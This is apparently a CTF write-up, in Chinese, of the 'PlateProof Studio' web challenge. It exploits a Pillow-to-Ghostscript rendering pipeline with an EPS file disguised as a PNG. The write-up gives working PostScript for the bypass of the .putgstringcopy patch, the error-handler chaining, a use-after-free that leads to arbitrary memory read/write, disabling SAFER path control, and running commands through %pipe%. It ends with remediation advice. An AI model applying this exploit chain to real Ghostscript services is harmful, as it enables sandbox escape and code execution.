# PlateProof Studio — 解题记录

## 1. 题目与结果

| 项目 | 内容 |
|---|---|
| 题目 | PlateProof Studio |
| 类型 | WEB / 图像处理链 / Ghostscript 沙箱逃逸 |
| 分值 | 1000 PT |
| 目标 | 获取 `/flag` |
| 在线实例 | `http://.xctf.org.cn:80/` |
| Artifact ID | `4b48ec91a530812a113da5c8` |
| Job ID | `32861be30bdaab84` |

最终 flag：

```text
flag{脱敏}
```

服务端 worker 日志中的回显：

```text
[worker] decoder diagnostics:
flag{脱敏}
```

---

## 2. 应用结构与攻击面

技术栈：

```text
Python 3.11
Flask 3.0.3
Pillow 13.0.0
GhostPDL / Ghostscript 10.08.0
```

权限模型：

```text
/flag        root:root 0400
/readflag    root:root 4755（setuid 静态程序，只负责读取 /flag 并写到 stdout）
Web / worker uid 10001
```

### 2.1 上传检查

`POST /upload` 的校验流程：

1. 表单字段名必须为 `image`；
2. 文件名后缀必须在 `.png`、`.jpg`、`.jpeg` 中；
3. multipart 中声明的 MIME 必须为 `image/png` 或 `image/jpeg`；
4. 文件不超过 6 MiB；
5. `storage.inspect_upload(data)` 用 Pillow 打开内容：

```python
with Image.open(io.BytesIO(data)) as image:
    return {
        "format": (image.format or "UNKNOWN").upper(),
        "width": int(image.width),
        "height": int(image.height),
        "mode": image.mode,
    }
```

6. 仅检查宽高在 `1..8192`，**没有检查 `probe["format"]` 是否真的为 PNG/JPEG**。

因此可以提交：

```text
文件名：calibration.png
MIME：image/png
实际内容：EPS / PostScript
```

上传后页面会明确显示：

```text
Declared type:  image/png
Detected encoding: EPS
```

但仍可正常进入渲染队列。

### 2.2 队列与渲染

`POST /artifacts/<id>/publish` 只再次检查声明类型与文件后缀，随后把任务写入 SQLite 队列。

worker 逻辑：

```python
completed = subprocess.run(
    [sys.executable, "-m", "app.render_job", job["id"]],
    stdout=subprocess.PIPE,
    stderr=subprocess.PIPE,
    ...
)
log = (completed.stdout + completed.stderr).decode(...)
echo = diagnostics.consume_echo()
if echo:
    log += "\n[worker] decoder diagnostics:\n" + echo + "\n"
```

`render_job` 调用：

```python
rendered = render.render_preview(source, preview)
```

`render_preview` 的执行顺序：

```python
with storage.open_artifact(artifact_path) as image:
    decoded = decode.decode(image)          # image.load()
    if decoded.format not in ("PNG", "JPEG"):
        raise RenderError(...)
    preview = decoded.convert("RGB")
    preview.thumbnail((512, 512))
    preview.save(preview_path, format="PNG")
```

格式白名单检查发生在 `decode.decode(image)` 之后，已经太晚。

### 2.3 回显通道

应用配置：

```python
ECHO_PATH = "/tmp/.plateproof-echo"
```

worker 在每次渲染子进程结束后读取该文件前 8192 字节，并直接附加到 artifact 页面的任务日志。这提供了稳定的带外回显通道。

---

## 3. 从 Pillow 进入 Ghostscript

上传内容为 EPS 时，`Pillow.EpsImagePlugin` 的 `_accept()` 会根据 `%!PS` 头识别格式。

`Image.open()` 只解析 EPS 头部的 `%%BoundingBox`，不会执行渲染；真正调用 Ghostscript 的入口是：

```python
image.load()
```

最终 worker 中的 Ghostscript 命令等价于：

```text
gs -q -g100x100 -r72x72 -dBATCH -dNOPAUSE -dSAFER \
   -sDEVICE=pnmraw \
   -sOutputFile=/tmp/tmpXXXX \
   -c '0 0 translate' \
   -f /data/uploads/<artifact_id> \
   -c 'showpage'
```

因此攻击者可控的不仅是普通图像像素，而是会被 Ghostscript 解释执行的 PostScript 程序。

---

## 4. 10.08.0 的 `.putgstringcopy` 补丁绕过

目标版本恰好为 GhostPDL 10.08.0。该版本对 CVE-2026-125396 做了不完整修复，对应公开问题 Ghostscript Bug 710119。

### 4.1 10.08.0 中的防护代码

`Resource/Init/gs_fonts.ps` 中：

```postscript
/.putgstringcopy {
  dup type /stringtype eq
  2 index type /nametype eq and
  3 index type /dicttype eq and {
    2 index gcheck currentglobal
    2 copy eq {
      pop pop .forceput
    } executeonly {
      5 1 roll setglobal
      dup length string copy
      .forceput setglobal
    } executeonly ifelse
  } {
    /.putgstringcopy cvx /typecheck signalerror
  } ifelse
} .forcebind odef
```

修复只检查了操作数类型，未检查字符串是否可读。

### 4.2 原始 CVE-2026-125396 PoC 为什么失效

原始公开 PoC 通过 Type 1 字体加载过程把文件名字符串替换成数组。

在 10.08.0 中，数组在进入特权分支前就被 `dup type /stringtype eq ...` 拦住，以 `/typecheck` 结束；无法再像旧版本那样在 `copy` 处恢复执行并进入 `.forceput`。

### 4.3 `noaccess` 字符串绕过

把字体加载器中的文件名操作数替换为 `noaccess` 字符串：

```postscript
userdict /BadOperand 32 string noaccess put
```

它仍然具有 `stringtype`，所以能通过 10.08.0 的类型检查并进入：

```postscript
5 1 roll setglobal
dup length string copy
.forceput setglobal
```

随后执行 `dup length` 时，因为字符串是 `noaccess`，抛出 `/invalidaccess`。

### 4.4 两个错误处理器接力

Type 1 字体中的代码先保存当前操作数栈，再遍历并把栈上的字符串操作数换成 `BadOperand`，最后恢复该栈。这样字体加载器原本持有的文件名就变成了 `noaccess` 字符串。

`/invalidaccess` 触发时，操作数栈顶部为：

```text
错误标记 /--.putgstringcopy--
重复的 noaccess 字符串 Sdup
原始 noaccess 字符串 S
名字 /PathLoad
目标字典 D
保存的分配模式 gc=false
```

自定义 `/invalidaccess` 处理器：

```postscript
errordict /invalidaccess {
  userdict /Trap known { userdict /Trap get } { false } ifelse
  {
    pop pop pop       % 去掉错误标记、Sdup、原 S
    0 array 0         % 留一个非字符串对象和 string 需要的长度 0
  } { OldInvalid } ifelse
} bind put
```

处理器返回后，解释器从 `dup length` 之后的 `string` 继续：

1. `string` 消耗栈顶的 `0`，生成一个空字符串；
2. 此时栈顶变成 `array` 和 `string`；
3. 随后的 `copy` 因源与目标类型不一致抛出 `/typecheck`。

此时再调用自定义 `/typecheck` 处理器：

```postscript
errordict /typecheck {
  userdict /Trap known { userdict /Trap get } { false } ifelse
  {
    userdict /Trap false put
    pop pop pop pop pop   % 去掉错误标记、新字符串、dummy array、name、dict
    userdict /TargetDict get
    userdict /TargetKey get
    userdict /TargetValue get
  } { OldTypecheck } ifelse
} bind put
```

此时栈上只剩原分配模式 `false`，处理器压入：

```text
TargetDict TargetKey TargetValue
```

处理器返回后，解释器正好从 `copy` 后面的 `.forceput` 继续执行；`setglobal` 再消耗原先保存的 `false`。

---

## 5. 从 UAF 到原生任意读写

### 5.1 跨 `restore` 的悬空字符串

关键对象：

```postscript
/TargetDict systemdict def
/TargetKey /GHOSTESCAPE_DANGLING def
/Snapshot save def
/TargetValue 2048 string def
0 1 2047 { TargetValue exch 65 put } for
{ /GSLoaderProbe findfont pop } stopped pop
Snapshot restore
```

`TargetValue` 在 `save` 之后创建，属于 local VM。`.forceput` 将它写入全局且受保护的 `systemdict`。

`Snapshot restore` 释放了 `TargetValue` 的本地存储，但 `systemdict` 中仍保留指向它的字符串引用：

```postscript
/Dangling systemdict /GHOSTESCAPE_DANGLING get def
```

得到悬空的 2048 字节字符串视图。

### 5.2 引用重叠探测

随后分配 512 个数组，每个包含 32 个整数标记 `0x12345678`（十进制 `305419896`）：

```postscript
/Marker 305419896 def
/Changed 305419897 def
/Victims 512 array def

0 1 511 {
  /I exch def
  32 array dup 0 1 31 { Marker put dup } for pop
  Victims I 3 -1 roll put
} for
```

新的 PostScript `ref` 复用了原先字符串释放后的存储。

在小端内存中，`0x12345678` 的字节序列是：

```text
78 56 34 12
```

遍历 `Dangling` 找到该序列的位置 `Offset`，把首字节 `0x78` 改成 `0x79`，再扫描 `Victims`，即可找出被修改的数组元素 `Victims[ArrayIndex][Slot]`。

此时 `Dangling` 的字节视图直接覆盖一个存活的 16 字节 `ref`：

```text
RefBase = Offset - 8
```

为什么减 8：`ref` 的值字段位于偏移 `+8`。

### 5.3 `ref` 内存布局

x86-64 下 Ghostscript 的 `ref` 为 16 字节：

```c
struct tas_s {
    ushort type_attrs;   // +0
    ushort _pad;         // +2
    uint32_t rsize;      // +4
};

struct ref_s {
    struct tas_s tas;    // +0 .. +7
    union ref_value value; // +8 .. +15
};
```

字符串类型的 `type_attrs` 高字节为 `t_string`，低字节存放可读、可写、可执行和 VM 空间属性；`rsize` 是字符串长度；`value.bytes` 是数据指针。

### 5.4 操作符分派验证

将重叠槽位设置为真正的 `/mul` 操作符引用并执行：

```text
BEFORE=319
```

再把该槽位替换为 `/sub`，复制 `/sub` 的真实 C 函数指针到 `/mul` 引用的函数指针字节，并调用同一个引用：

```text
HIJACKED=18
```

最后恢复完整 16 字节引用：

```text
RESTORED=319
```

实际在线日志：

```text
BEFORE=319
HIJACKED=18
RESTORED=319
```

这证明已经可以任意修改存活 PostScript `ref` 的指针字段及函数分派。

### 5.5 伪造任意地址字符串视图

1. 创建一个真正的可写字符串 `Model`；
2. 把 `Model` 的引用写入重叠槽位；
3. 通过 `Dangling` 读出该真实字符串引用的 16 字节头，保存为 `StrHeader`；
4. 每次伪造时，通过 `Dangling` 把 `StrHeader[0..7]` 和目标 64 位地址写入重叠槽位：

```postscript
/Forge {
  /Addr exch def
  0 1 7 {
    /I exch def
    Dangling RefBase I add StrHeader I get put
  } for
  0 1 7 {
    /I exch def
    Dangling RefBase 8 add I add Addr 255 and put
    /Addr Addr -8 bitshift def
  } for
  Victims ArrayIndex get Slot get
} bind def
```

返回的 PostScript 字符串就是一个长度为 256、数据指针指向任意原生地址的可写视图，可直接用 `get` / `put` 读写目标内存。

---

## 6. 定位并关闭 `path_control_active`

Ghostscript 的 `-dSAFER` 原生路径控制状态位于：

```text
gx_device.memory              offset 0x18
gs_memory_t.gs_lib_ctx        offset 0xd0
gs_lib_ctx_t.core             offset 0x08
gs_lib_ctx_core_t.path_control_active   offset 0x9c (156)
```

利用重叠槽位和伪造字符串视图逐级追踪：

```text
P0 = *(Dangling + RefBase + 8)   // currentdevice 引用的 psi_device_ref*
P1 = *(P0 + 0x00)                // psi_device_ref.device -> gx_device*
P2 = *(P1 + 0x18)                // gx_device.memory -> gs_memory_t*
P3 = *(P2 + 0xd0)                // gs_memory_t.gs_lib_ctx -> gs_lib_ctx_t*
P4 = *(P3 + 0x08)                // gs_lib_ctx_t.core -> gs_lib_ctx_core_t*
```

在线实例实际读出的地址：

```text
P0=94134423731496
P1=94134422009688
P2=94134421436888
P3=94134421425232
P4=94134421425472
```

读取 `P4 + 156`：

```text
PATHCTL_BEFORE=1
```

通过伪造的字符串视图把四个字节清零：

```postscript
V4 156 0 put
V4 157 0 put
V4 158 0 put
V4 159 0 put
```

再次验证：

```text
PATHCTL_AFTER=0
CONTROLSTATE=false
```

原生命令行上的 `-dSAFER` 没有变化，但 Ghostscript 内部的路径控制已经失效。

---

## 7. 命令执行与回显

路径控制失效后，PostScript 的 `%pipe%` 设备可用：

```postscript
{
  (%pipe%/readflag > /tmp/.plateproof-echo) (r) file closefile
  (PIPE_OK) =
} stopped { (PIPE_FAIL) = } if
```

`/readflag` 是 setuid-root 的辅助程序，会把 `/flag` 输出到 stdout；重定向将结果写入 worker 约定的诊断文件。

worker 不管渲染子进程成功与否，都会在之后读取 `/tmp/.plateproof-echo` 并追加到任务日志：

```text
[worker] decoder diagnostics:
flag{脱敏}
```

本次利用中，幽灵脚本在写入有效预览前执行了 `quit`，所以后续 Pillow 打开临时输出为空并抛出了 `UnidentifiedImageError`。但该异常发生在代码执行之后，且 worker 仍会读取 echo 文件，因此不影响取 flag。

---

## 8. 在线利用结果

上传：

```text
POST /upload
filename = calibration.png
Content-Type = image/png
实际内容 = final_exploit.eps
```

服务端返回：

```text
HTTP/1.1 303 See Other
Location: /artifacts/4b48ec91a530812a113da5c8
```

队列任务：

```text
job = 32861be30bdaab84
```

在线 worker 日志摘录：

```text
[render] job=32861be30bdaab84 artifact=4b48ec91a530812a113da5c8
file='calibration.png' declared='image/png' detected='EPS'
BEFORE=319
HIJACKED=18
RESTORED=319
P0=94134423731496
P1=94134422009688
P2=94134421436888
P3=94134421425232
P4=94134421425472
PATHCTL_BEFORE=1
PATHCTL_AFTER=0
CONTROLSTATE=false
PIPE_OK
Traceback (most recent call last):
  ...
PIL.UnidentifiedImageError: cannot identify image file '/tmp/tmph4qxt164'

[worker] decoder diagnostics:
flag{脱敏}
```

---

## 9. 关键 PoC 代码

完整 payload 位于 [final_exploit.eps](</E:/dsh/plateproof/final_exploit.eps>)。

EPS 头：

```postscript
%!PS-Adobe-3.0 EPSF-3.0
%%BoundingBox: 0 0 100 100
%%Title: calibration plate
%%EndComments
```

关键绕过片段：

```postscript
% 在 Type 1 字体内部，把字体加载器的文件名操作数替换为 noaccess 字符串
userdict /BadOperand 32 string noaccess put

errordict /invalidaccess {
  userdict /Trap known { userdict /Trap get } { false } ifelse
  {
    pop pop pop
    0 array 0
  } { OldInvalid } ifelse
} bind put
```

通过 `noaccess` 进入特权分支，在 `dup length` 处产生 `/invalidaccess`；处理器把栈整理成 `[gc, D, N, dummyArray, 0]`，让随后的 `string copy` 抛 `/typecheck`；原有 `typecheck` 处理器再弹出错误现场并压入 `TargetDict TargetKey TargetValue`，恢复在 `.forceput` 处执行。

完整的自动化脚本位于 [solve_target.py](</E:/dsh/plateproof/solve_target.py>)。

---

## 10. 根因与修复建议

1. **GhostPDL 版本过旧**
   - 升级到包含 10.08.1 安全修复的版本；长期应使用已移除 `.forceput`、并把 `.putgstringcopy` 移入 C 实现的版本。
2. **文件类型白名单检查顺序错误**
   - 不能只信扩展名和声明 MIME。
   - 应在进入渲染队列前拒绝 EPS/PS/PDF 等可编程格式，而不是等 `image.load()` 已经调用 Ghostscript 后才检查 `decoded.format`。
3. **Pillow 的 EPS 插件会启动外部 Ghostscript**
   - 仅调用 `Image.open()` 做检查不够，后续 `load()`/`crop()`/`thumbnail()` 都可能触发 Ghostscript。
   - 对纯 PNG/JPEG 业务，可在打开阶段严格核验 magic 与解码器结果，并禁用 EPS 插件。
4. **缺少 OS 级隔离**
   - `-dSAFER` 是解释器内部策略，不等同于 seccomp、容器或低权限进程隔离。
   - 图像解码应放在独立沙箱 worker 中，仅授予必要的只读输入目录和无网络权限。
5. **setuid 辅助程序与可预测的日志回显路径扩大了影响**
   - worker 能够执行 `/readflag`，且会把 `/tmp/.plateproof-echo` 内容展示给用户，使 PostScript 命令执行可直接升级为 flag 泄露。
   - 生产环境不应通过 setuid helper 为全沙箱内任意代码提供敏感文件读取能力。

---

## 11. 本地分析产物

```text
plateproof/
├── final_exploit.eps                 # 最终 EPS payload
├── solve_target.py                   # 上传、发布、轮询日志并提取 flag
├── romfs_extracted/
│   └── Resource/Init/gs_init.ps      # 从目标 gs 二进制提取出的内嵌初始化程序
├── research/
│   ├── exp3.ps                       # 10.08.0 noaccess 补丁绕过
│   ├── exp4.ps                       # 原生指针遍历 + 关闭 path control + %pipe%
│   ├── artifact_4b48ec91a530812a113da5c8_latest.html  # 在线任务日志证据
│   └── upload_4b48ec91a530812a113da5c8.html
└── runtime/ghostpdl/bin/gs           # 与题目固定 SHA-256 一致的运行时二进制
```

题目给定的目标 `gs` SHA-256：

```text
83ad15841f0d8fdb4c33d83c103e556ee71741b250ae25900d77a74806626d78
```
